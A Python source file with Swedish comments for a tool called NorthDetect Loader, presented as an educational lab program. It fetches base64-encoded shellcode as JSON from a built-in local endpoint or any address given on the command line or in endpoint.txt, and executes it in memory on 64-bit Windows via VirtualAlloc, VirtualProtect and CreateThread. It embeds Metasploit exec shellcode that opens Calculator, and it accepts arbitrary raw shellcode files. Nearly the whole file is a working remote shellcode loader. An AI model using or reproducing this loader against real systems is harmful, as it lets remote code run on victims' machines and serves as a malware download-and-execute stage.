#!/usr/bin/env python3
"""NorthDetect Loader: hämtar shellcode från en REST-endpoint och kör den i minnet.

Utbildningsverktyg för isolerad labbmiljö. Det här programmet är hela loadern,
och endpointen sitter i den: loadern serverar demolasten på en egen endpoint,
hämtar den därifrån med biblioteket requests, läser fältet "payload" i
JSON-svaret som base64 och kör bytena i sitt eget minne på Windows.
Demolasten öppnar Kalkylatorn och gör ingenting annat. Loadern startar inget
program själv: Kalkylatorn kommer från shellcoden.

Adressen till endpointen är godtycklig: en annan http://- eller https://-adress
som argument eller i endpoint.txt bredvid programmet går till en endpoint var
som helst, så länge den svarar med JSON.

    python loader.py                                   # den inbyggda endpointen, annars endpoint.txt
    python loader.py http://10.0.0.5:8000/payload      # vilken endpoint som helst med JSON
"""

from __future__ import annotations

import argparse
import base64
import binascii
import ctypes
import hashlib
import json
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import requests

from identity import VERSION, MenuFormatter, banner, help_text, report

ABOUT = ("NorthDetect Loader is a loader for education, security research and lab testing "
         "with written permission. It serves the demo payload on an endpoint inside the program, "
         "fetches it from there with the library requests, or from any endpoint whose address is "
         "given, and runs the bytes in its own memory on 64-bit Windows. The demo payload opens "
         "Calculator and nothing else.")
EXAMPLES = ("examples:\n"
            "  python loader.py                                   # the built-in endpoint, else endpoint.txt "
            "next to the program\n"
            "  python loader.py http://10.0.0.5:8000/payload      # any endpoint that answers with JSON")
TIMEOUT = (5, 10)  # sekunder: anslutningen, sedan svaret

# Den inbyggda endpointen: loadern serverar lasten på den här adressen och
# hämtar den där. En adress som argument eller i endpoint.txt går någon annan stans.
ENDPOINT = ("127.0.0.1", 8000)

# Demolasten: Metasploits windows/x64/exec med CMD=C:\\Windows\\System32\\calc.exe,
# 296 bytes. De fyra byten 229 till 232 är ändrade till E0 1D 2A 0A: hashen av
# ExitThread så som shellcoden själv räknar den. Lasten avslutar därför bara sin
# egen tråd. Samma bytes som src/payload_demo.h höll i version 0.1.0 och 0.2.0.
# SHA-256 8aa47dcf594680ceb9f7e68d8468065109f4b75388d884949a1568675a9b72b2
DEMO_PAYLOAD = bytes.fromhex(
    "fc4883e4f0e8c0000000415141505251564831d265488b5260488b5218488b5220488b7250"
    "480fb74a4a4d31c94831c0ac3c617c022c2041c1c90d4101c1e2ed524151488b52208b423c"
    "4801d08b80880000004885c074674801d0508b4818448b40204901d0e35648ffc9418b3488"
    "4801d64d31c94831c0ac41c1c90d4101c138e075f14c034c24084539d175d858448b402449"
    "01d066418b0c48448b401c4901d0418b04884801d0415841585e595a41584159415a4883ec"
    "204152ffe05841595a488b12e957ffffff5d48ba0100000000000000488d8d0101000041ba"
    "318b6f87ffd5bbe01d2a0a41baa695bd9dffd54883c4283c067c0a80fbe07505bb4713726f"
    "6a00594189daffd5433a5c57696e646f77735c53797374656d33325c63616c632e65786500")

# Minnesstegen på Windows.
MEM_COMMIT, MEM_RESERVE, MEM_RELEASE = 0x1000, 0x2000, 0x8000
PAGE_READWRITE, PAGE_EXECUTE_READ = 0x04, 0x20
INFINITE = 0xFFFFFFFF


class LoaderError(Exception):
    """Ett fel som användaren kan rätta till. Meddelandet är hela förklaringen."""


# ---------- Endpointen inuti loadern ----------

def make_handler(payload: bytes) -> type[BaseHTTPRequestHandler]:
    """En förfrågningshanterare som svarar med lasten som JSON på /payload."""
    document = json.dumps({"payload": base64.b64encode(payload).decode("ascii")}).encode("utf-8")
    start = json.dumps({"name": "NorthDetect Loader reference endpoint", "payload_url": "/payload",
                        "bytes": len(payload), "sha256": hashlib.sha256(payload).hexdigest()}).encode("utf-8")

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            body, status = {"/": (start, 200), "/payload": (document, 200)}.get(
                self.path, (b'{"error": "not found"}', 404))
            # Loggningen kommer före svaret: den som frågar ska kunna läsa raden så fort svaret är klart.
            report("info", f"{self.client_address[0]} GET {self.path} {status} "
                           f"{self.headers.get('User-Agent', '-')}")
            self.send_response(status)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *arguments):  # varje förfrågan skrivs ovan med [INFO ]
            pass

    return Handler


def start_endpoint(payload: bytes) -> ThreadingHTTPServer | None:
    """Startar endpointen i en bakgrundstråd. Returnerar servern, eller None när adressen är upptagen."""
    try:
        server = ThreadingHTTPServer(ENDPOINT, make_handler(payload))
    except OSError:
        return None
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def endpoint_payload(path_text: str | None) -> bytes:
    """Demolasten, eller innehållet i lastfilen som ges med --payload (endast för isolerad labb)."""
    if not path_text:
        return DEMO_PAYLOAD
    try:
        return Path(path_text).read_bytes()
    except OSError:
        raise LoaderError(f"The payload file can not be read: {path_text}") from None


# ---------- Adressen, hämtningen och körningen ----------

def endpoint_file() -> Path:
    """endpoint.txt bredvid programmet: loader.py, eller exe-filen när loadern är byggd."""
    program = sys.executable if getattr(sys, "frozen", False) else __file__
    return Path(program).resolve().with_name("endpoint.txt")


def endpoint_address(argument: str | None, default: str) -> str:
    """Endpointens adress: argumentet, annars första raden i endpoint.txt, annars default."""
    if argument:
        return argument
    path = endpoint_file()
    try:
        text = path.read_text(encoding="utf-8-sig").strip()
    except FileNotFoundError:
        return default
    if not text:
        raise LoaderError(f"{path.name} is empty: write the address on one line")
    return text.splitlines()[0]


def fetch(address: str) -> bytes:
    """Hämtar lasten: en GET med requests, JSON i svaret, fältet "payload" i base64."""
    try:
        answer = requests.get(address, timeout=TIMEOUT)
    except (requests.exceptions.MissingSchema, requests.exceptions.InvalidSchema,
            requests.exceptions.InvalidURL):
        raise LoaderError(f"Not a valid http:// or https:// address: {address}") from None
    except requests.exceptions.SSLError:
        raise LoaderError(f"The certificate of {address} is not trusted by this computer") from None
    except (requests.exceptions.ConnectionError, requests.exceptions.Timeout,
            requests.exceptions.ChunkedEncodingError):
        raise LoaderError(f"No endpoint answers at {address}") from None
    except requests.exceptions.RequestException as error:  # övriga fel ur requests: samma text
        raise LoaderError(f"requests could not get {address}: {error}") from None
    if answer.status_code != 200:
        raise LoaderError(f"The endpoint answers with status {answer.status_code}, not 200")
    try:
        document = answer.json()
    except ValueError:
        raise LoaderError("The answer is not JSON") from None
    field = document.get("payload") if isinstance(document, dict) else None
    if not isinstance(field, str):
        raise LoaderError('The JSON has no field "payload" with text')
    try:
        payload = base64.b64decode(field, validate=True)
    except binascii.Error:
        raise LoaderError('The field "payload" is not base64') from None
    if not payload:
        raise LoaderError('The field "payload" is empty')
    return payload


def run(payload: bytes) -> int:
    """Kör lasten i det egna minnet och returnerar trådens slutkod.

    Allokerar minne, kopierar lasten dit, gör minnet körbart, startar en tråd
    vid minnets början, väntar tills tråden är slut och frigör minnet.
    """
    if sys.platform != "win32" or ctypes.sizeof(ctypes.c_void_p) != 8:
        raise LoaderError("The loader runs on 64-bit Windows only.")
    from ctypes import wintypes

    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    # Typerna anger bredden på varje argument och svar. Utan dem tar ctypes ett
    # 32-bitars svar från VirtualAlloc, och en adress över 4 GiB blir fel.
    kernel32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, wintypes.DWORD, wintypes.DWORD]
    kernel32.VirtualAlloc.restype = ctypes.c_void_p
    kernel32.VirtualProtect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, wintypes.DWORD,
                                        ctypes.POINTER(wintypes.DWORD)]
    kernel32.CreateThread.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p, ctypes.c_void_p,
                                      wintypes.DWORD, ctypes.POINTER(wintypes.DWORD)]
    kernel32.CreateThread.restype = wintypes.HANDLE
    kernel32.WaitForSingleObject.argtypes = [wintypes.HANDLE, wintypes.DWORD]
    kernel32.GetExitCodeThread.argtypes = [wintypes.HANDLE, ctypes.POINTER(wintypes.DWORD)]
    kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
    kernel32.VirtualFree.argtypes = [ctypes.c_void_p, ctypes.c_size_t, wintypes.DWORD]

    memory = kernel32.VirtualAlloc(None, len(payload), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)
    if not memory:
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        ctypes.memmove(memory, payload, len(payload))
        protection = wintypes.DWORD(0)
        if not kernel32.VirtualProtect(memory, len(payload), PAGE_EXECUTE_READ, ctypes.byref(protection)):
            raise ctypes.WinError(ctypes.get_last_error())
        thread = kernel32.CreateThread(None, 0, memory, None, 0, None)
        if not thread:
            raise ctypes.WinError(ctypes.get_last_error())
        kernel32.WaitForSingleObject(thread, INFINITE)
        code = wintypes.DWORD(0)
        kernel32.GetExitCodeThread(thread, ctypes.byref(code))
    finally:
        kernel32.VirtualFree(memory, 0, MEM_RELEASE)
    kernel32.CloseHandle(thread)
    return code.value


def main(argv: list[str] | None = None) -> int:
    arguments = sys.argv[1:] if argv is None else argv
    sys.stdout.reconfigure(line_buffering=True)  # loaderns och endpointens rader kommer i ordning
    parser = argparse.ArgumentParser(description=help_text(ABOUT), epilog=EXAMPLES,
                                     formatter_class=MenuFormatter)
    parser.add_argument("address", nargs="?",
                        help="any http:// or https:// address that answers with JSON; without it, the "
                             "first line of endpoint.txt next to the program, else the endpoint "
                             "inside the program")
    parser.add_argument("--payload",
                        help="raw shellcode in a .bin file that the endpoint inside the program serves, "
                             "for an isolated lab only. Without it the demo payload is served")
    parser.add_argument("--version", action="version", version=f"{parser.prog} {VERSION}")
    args = parser.parse_args(arguments)
    print(banner())
    try:
        served = endpoint_payload(args.payload)
        server = start_endpoint(served)
        if server:
            built_in = f"http://{server.server_address[0]}:{server.server_address[1]}/payload"
            report("ok", f"Endpoint {built_in} serves {len(served)} bytes")
        else:  # adressen är upptagen: något annat svarar där, eller en adress finns ändå
            built_in = f"http://{ENDPOINT[0]}:{ENDPOINT[1]}/payload"
        address = endpoint_address(args.address, built_in)
        report("info", f"GET {address}")
        payload = fetch(address)
        report("ok", f"Payload from the endpoint: {len(payload)} bytes")
        code = run(payload)
    except (LoaderError, OSError) as error:
        report("fail", str(error))
        return 1
    report("ok", f"The payload thread has ended with code {code}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
